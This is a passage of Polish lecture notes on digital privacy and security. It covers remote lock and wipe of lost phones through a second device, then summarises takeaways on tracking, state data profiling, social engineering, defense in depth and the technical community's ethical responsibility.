**Scenariusz idealny:** Masz **drugi czynnik uwierzytelniania** – tablet, laptop, zegarek. Możesz natychmiast:
- Zalogować się przez "Find My" (Apple) lub "Znajdź moje urządzenie" (Google)
- Zdalnie zablokować i wymazać urządzenie
- Zająć 9 zł miesięcznie za eSIM w zegarku to **dwa piwa mniej**, ale spokój ducha

**Lekcja:** **Zawsze miej drugi czynnik**. Dwa urządzenia zgubić trudniej. Współczesne zegarki firmowe (Apple Watch, Samsung Galaxy Watch) wymagają podłączenia do telefonu, ale mogą działać jako **zdalny kontroler** do blokady.

**Wstaw obrazek: `0 (3).pdf` (strona 211) – zdjęcie z wykładu i dyskusja**

---

## Podsumowanie i kluczowe wnioski

1. **Dane są nową walutą**: Każdy cyfrowy ślad ma wartość ekonomiczną. Prywatność to nie tylko prawo, ale **zasób**, który tracimy nieświadomie.

2. **Państwo jako Big Tech**: Systemy podatkowe (JPK, KSeF) to nie tylko kontrola, ale **narzędzie profilowania** na skalę niewyobrażalną jeszcze 10 lat temu.

3. **Cookies to tylko wierzchołek lodowy**: Trackery (piksele, RTB, DMP) tworzą **pełny profil zachowań**, który jest sprzedawany tysiącom firm w milisekundy.

4. **Socjotechnika działa na wszystkich**: Nawet najlepsze zabezpieczenia techniczne nie pomogą, jeśli użytkownik może być zmanipulowany. **6 reguł Cialdiniego** to broń masowego rażenia w rękach atakujących.

5. **Czynnik ludzki jest najsłabszym ogniwem**: Nie tylko przez błędy, ale przez **podatności psychologiczne**, które można wykorzystać.

6. **Ataki są hybrydowe**: Łączą techniczne exploit, socjotechnikę i wykorzystanie proceduralnych luk (Lex Superior, KNF).

7. **Obrona wymaga warstwowości**: Zabezpieczenie tylko na jednej warstwie OSI to porażka. **Defense in depth** to jedyny skuteczny model.

8. **Edukacja jest kluczowa**: W świecie, gdzie **99% użytkowników nie jest świadomych** śledzenia, państwo jako przyszła kadra techniczna musicie **trzymać rękę na pulsie** i **edukować innych**.

9. **Przyszłość to jeszcze większa integracja**: eSIM w zegarkach, tożsamość cyfrowa, KSeF, AI analizująca komunikację niewerbalną – wszystko to tworzy **cyfrową klatkę**, z której trudno będzie uciec.

10. **Bądźcie czujni**: Jak mówił prowadzący – **"Byliśmy w sieci wcześniej, nim powstało to pojęcie"**. Dlatego macie **odpowiedzialność** za tych, którzy nie rozumieją technologii tak jak wy.

**Finalna myśl:** Technologia sama w sobie jest neutralna. To, czy stanie się narzędziem wolności czy kontroli, zależy od **świadomości użytkowników** i **etyki tych, którzy ją budują**. Wy – jako przyszła kadra techniczna – będziecie mieli w rękach narzędzia, które mogą chronić lub niszczyć prywatność. Wybór należy do was.